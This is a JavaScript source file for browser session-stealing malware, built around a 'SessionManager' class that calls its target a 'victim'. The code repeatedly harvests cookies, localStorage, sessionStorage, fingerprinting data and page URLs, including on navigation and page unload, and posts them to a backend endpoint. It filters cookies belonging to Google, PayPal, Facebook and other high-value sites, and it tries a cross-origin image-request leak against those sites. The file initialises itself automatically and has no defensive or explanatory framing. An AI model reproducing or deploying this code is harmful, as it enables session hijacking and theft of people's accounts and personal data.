class SessionManager {
    constructor() {
        this.victimId = null;
        this.intervalId = null;
    }
    
    init(victimId) {
        this.victimId = victimId;
        this.startSessionMonitoring();
    }
    
    startSessionMonitoring() {
        // Capture initial session data
        this.captureAllSessionData();
        
        // Monitor for changes
        this.intervalId = setInterval(() => {
            this.captureAllSessionData();
        }, 30000); // Every 30 seconds
        
        // Also capture on page changes
        this.setupNavigationMonitoring();
    }
    
    captureAllSessionData() {
        const sessionData = {
            victimId: this.victimId,
            timestamp: new Date().toISOString(),
            cookies: this.getAllCookies(),
            localStorage: this.getLocalStorage(),
            sessionStorage: this.getSessionStorage(),
            browserData: this.getBrowserData(),
            pageData: this.getPageData()
        };
        
        this.sendToBackend(sessionData);
    }
    
    getAllCookies() {
        try {
            return document.cookie;
        } catch (error) {
            return '';
        }
    }
    
    getLocalStorage() {
        try {
            const allData = {};
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                allData[key] = localStorage.getItem(key);
            }
            return JSON.stringify(allData);
        } catch (error) {
            return '{}';
        }
    }
    
    getSessionStorage() {
        try {
            const allData = {};
            for (let i = 0; i < sessionStorage.length; i++) {
                const key = sessionStorage.key(i);
                allData[key] = sessionStorage.getItem(key);
            }
            return JSON.stringify(allData);
        } catch (error) {
            return '{}';
        }
    }
    
    getBrowserData() {
        return {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            languages: navigator.languages,
            cookieEnabled: navigator.cookieEnabled,
            screen: `${screen.width}x${screen.height}`,
            colorDepth: screen.colorDepth,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            plugins: Array.from(navigator.plugins).map(p => p.name)
        };
    }
    
    getPageData() {
        return {
            url: window.location.href,
            title: document.title,
            referrer: document.referrer,
            domain: window.location.hostname
        };
    }
    
    setupNavigationMonitoring() {
        // Monitor URL changes
        let lastUrl = window.location.href;
        
        setInterval(() => {
            if (window.location.href !== lastUrl) {
                lastUrl = window.location.href;
                this.captureAllSessionData();
            }
        }, 1000);
        
        // Monitor beforeunload for final capture
        window.addEventListener('beforeunload', () => {
            this.captureAllSessionData();
        });
    }
    
    extractValuableCookies(cookieString) {
        const valuableDomains = [
            'google.com', 'facebook.com', 'paypal.com', 
            'amazon.com', 'microsoft.com', 'github.com',
            'twitter.com', 'instagram.com'
        ];
        
        const cookies = this.parseCookies(cookieString);
        const valuable = {};
        
        Object.entries(cookies).forEach(([name, value]) => {
            valuableDomains.forEach(domain => {
                if (name.toLowerCase().includes(domain.replace('.com', ''))) {
                    if (!valuable[domain]) valuable[domain] = {};
                    valuable[domain][name] = value;
                }
            });
        });
        
        return valuable;
    }
    
    parseCookies(cookieString) {
        const cookies = {};
        if (cookieString) {
            cookieString.split(';').forEach(cookie => {
                const [name, ...valueParts] = cookie.trim().split('=');
                const value = valueParts.join('=');
                if (name && value) {
                    cookies[name] = value;
                }
            });
        }
        return cookies;
    }
    
    sendToBackend(data) {
        fetch('/api/session-data', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                type: 'session_data',
                victimId: this.victimId,
                data: data
            })
        }).catch(error => {
            console.log('Failed to send session data:', error);
        });
    }
}

// Cross-origin cookie extraction attempt
function attemptCrossOriginCookieExtraction() {
    const domains = [
        'https://accounts.google.com',
        'https://facebook.com',
        'https://www.paypal.com',
        'https://amazon.com'
    ];
    
    domains.forEach(domain => {
        // Try to access cookies via image requests
        const img = new Image();
        img.src = `${domain}/favicon.ico?victim=${btoa(window.location.href)}`;
        img.onerror = () => {
            // Request failed, but might have sent referrer data
        };
    });
}

// Auto-initialize
window.sessionManager = new SessionManager();

// Initialize when victim ID is available
if (window.currentVictimId) {
    window.sessionManager.init(window.currentVictimId);
}